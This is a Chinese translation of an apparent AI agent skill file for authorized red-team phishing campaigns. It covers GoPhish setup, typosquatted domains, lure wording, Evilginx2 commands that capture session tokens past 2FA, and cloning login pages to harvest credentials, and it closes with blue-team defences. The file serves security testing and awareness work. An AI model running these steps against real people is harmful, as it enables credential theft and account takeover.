---
name: phishing-and-social-engineering-campaigns
title: 钓鱼与社会工程活动
description: 为红队演练规划并执行经授权的钓鱼与社会工程活动。在开展模拟社会工程攻击（包括邮件钓鱼、鱼叉钓鱼、语音钓鱼、 pretexting 与凭据收集）时使用本技能。涵盖 GoPhish 搭建、pretext 设计、payload 投递以及衡量人员脆弱性。任何测试前均需明确的书面授权。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [phishing, social-engineering, spear-phishing, credential-harvesting, gophish, red-team, initial-access, vishing]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/initial-access/phishing-and-social-engineering-campaigns/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 钓鱼与社会工程活动

## 使用场景
- 在经授权的红队演练中测试人员的安全意识
- 在为组织模拟 APT 初始访问向量时
- 在评估邮件安全控制（SPF、DKIM、DMARC、邮件网关）时
- 在衡量组织的钓鱼易感性基线时
- 在测试安全意识培训的有效性时

**⚠️ 关键**：绝不在没有明确书面授权（交战规则）的情况下执行社会工程攻击。所有攻击都必须限定范围、限定时间，并经组织领导层批准。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当工具
- 理解目标技术栈与架构
- 已准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：OSINT 与目标画像

```bash
# 收集目标组织的情报
# LinkedIn 枚举
# - 员工姓名、职位、邮箱格式
# - 新入职员工（更易受影响）
# - 组织结构

# 发现邮箱格式
# 测试常见模式：first.last@、f.last@、first_last@
# 使用 hunter.io、phonebook.cz 或 email-format.com

# 公司情报
# - 近期新闻/事件（pretext 素材）
# - 使用的技术（设计针对特定技术的 pretext）
# - 合作伙伴组织（第三方 pretext）
# - 办公地点（物理社会工程）

# 邮箱验证
# 在不发送邮件的情况下验证邮箱是否存在
# 工具：verify-email、emailhippo、hunter.io verify
```

### 阶段 2：基础设施搭建

```bash
# GoPhish 搭建
docker pull gophish/gophish
docker run -d --name gophish -p 3333:3333 -p 8080:8080 gophish/gophish

# 访问管理面板：https://localhost:3333
# 默认凭据：admin / <check docker logs>

# 为钓鱼配置域名
# 1. 注册一个仿冒域名（typosquatting）
#    target.com → target-security.com、targetsupport.com
# 2. 配置 DNS 记录：
#    - A 记录 → 钓鱼服务器 IP
#    - MX 记录 → 钓鱼服务器
#    - SPF 记录：v=spf1 ip4:YOUR_IP ~all
#    - DKIM：生成并添加 DKIM 记录
#    - DMARC：v=DMARC1; p=none;
# 3. SSL 证书（Let's Encrypt）
sudo certbot certonly --standalone -d phish-domain.com

# 邮件发送配置
# 方案 1：SMTP 服务器（postfix）
# 方案 2：第三方邮件服务
# 方案 3：Office 365 失陷账户（用于绕过测试）
```

### 阶段 3：Pretext 设计

```
# 有效的 pretext 类别：

# 1. 紧迫性类
- "您的账户将在 24 小时后被锁定"
- "检测到可疑登录 — 立即验证"
- "付款失败 — 更新您的账单信息"

# 2. 权威类
- "IT 部门：强制安全更新"
- "CEO/CFO：需要紧急电汇"
- "HR：年度福利登记截止日期"

# 3. 好奇类
- "您共享的文档已可供审阅"
- "第四季度薪资调整通知"
- "您收到一条新语音留言"

# 4. 恐惧类
- "您的账户已被攻陷"
- "法律通知：需要采取行动"
- "检测到您的账户存在政策违规"

# 5. 时事/季节性
- "报税季：提交 W-2/税务表格"
- "开放登记期：更新福利"
- "COVID/远程办公政策更新"

# 6. 第三方冒充
- "Microsoft 365：密码到期通知"
- "DocuSign：请审阅并签署"
- "Zoom：会议录制已可用"
```

### 阶段 4：凭据收集页面

```bash
# Evilginx2 — 高级 MitM 钓鱼（可捕获 2FA）
sudo evilginx2

# 配置 phishlet（例如 Office 365）
config domain phish-domain.com
config ip YOUR_IP
phishlets hostname o365 login-phish-domain.com
phishlets enable o365

# 创建诱饵
lures create o365
lures get-url 0
# → https://login-phish-domain.com/xyz...
# 受害者完成真实登录，会话令牌被捕获

# GoPhish 凭据收集：
# 1. 创建落地页（克隆目标登录页）
# 2. Import Site → 输入目标登录页的 URL
# 3. 勾选 "Capture Submitted Data" 与 "Capture Passwords"
# 4. 设置捕获后重定向到真实站点

# 自定义克隆页面
# wget -r -l 1 https://target.com/login
# 修改表单 action 指向 GoPhish
# 添加隐藏的跟踪像素/JavaScript
```

### 阶段 5：活动执行

```bash
# GoPhish 活动设置：
# 1. Sending Profile：配置 SMTP 设置
# 2. Email Template：制作钓鱼邮件
#    - 使用个性化：{{.FirstName}}、{{.Email}}
#    - 包含跟踪像素：{{.TrackingURL}}
#    - 钓鱼链接：{{.URL}}
# 3. Landing Page：凭据收集页面
# 4. User Group：导入目标邮箱列表
# 5. Campaign：组合所有要素，设定发送时间

# 活动最佳实践：
# - 分批少量发送（避免触发垃圾邮件过滤器）
# - 在业务时间发送（当地时间上午 9-11 点）
# - 个性化邮件（鱼叉钓鱼）
# - 使用逼真的显示名称
# - 使邮件模板与 pretext 场景匹配
# - 包含退订链接（看起来更合法）

# 在 GoPhish 仪表盘中跟踪指标：
# - 已发送邮件
# - 已打开邮件（跟踪像素）
# - 已点击链接
# - 已提交凭据
# - 已向安全团队报告
```

### 阶段 6：报告与指标

```
活动报告模板：
=========================
活动：[名称]
持续时间：[开始日期] — [结束日期]
目标：[目标数量]

结果：
  已发送邮件：           500
  已送达邮件：           487 (97.4%)
  已打开邮件：           312 (64.1%)
  已点击链接：           156 (32.0%)
  已提交凭据：            78 (16.0%)
  已向 IT 报告：          23 (4.7%)

部门细分：
  HR：        45% 点击率
  Finance：   38% 点击率
  IT：        12% 点击率
  Engineering：15% 点击率

建议：
1. 强制安全意识培训（重点为 HR、Finance）
2. 实施抗钓鱼 MFA（FIDO2/WebAuthn）
3. 为外部邮件部署邮件横幅提示
4. 改进钓鱼报告机制（一键报告按钮）
5. 每季度开展钓鱼模拟
```

## 🔵 蓝队检测
- **邮件安全**：强制执行 SPF、DKIM、DMARC（reject 策略）
- **链接扫描**：对凭据收集页面进行实时 URL 分析
- **MFA**：部署抗钓鱼 MFA（FIDO2 密钥，而非短信）
- **用户报告**：在邮件客户端中提供便捷的钓鱼报告按钮
- **SIEM 告警**：检测来自未知域名的大规模凭据提交
- **意识培训**：定期钓鱼模拟并跟进培训

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 鱼叉钓鱼 | 使用个性化 pretext 针对特定个人的钓鱼 |
| 凭据收集 | 克隆登录页面以捕获用户名与密码 |
| MitM 钓鱼 | 代理真实登录以捕获会话令牌（绕过 2FA） |
| Pretexting | 编造虚构场景以操纵目标 |
| 语音钓鱼（Vishing） | 通过电话进行的语音钓鱼 |
| 捕鲸（Whaling） | 针对 C 级高管的钓鱼 |


## 输出格式
```
钓鱼与社会工程活动 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- MITRE ATT&CK：[T1566 — Phishing](https://attack.mitre.org/techniques/T1566/)
- GoPhish：[Official Documentation](https://docs.getgophish.com/)
- Evilginx2：[GitHub](https://github.com/kgretzky/evilginx2)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/initial-access/phishing-and-social-engineering-campaigns/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
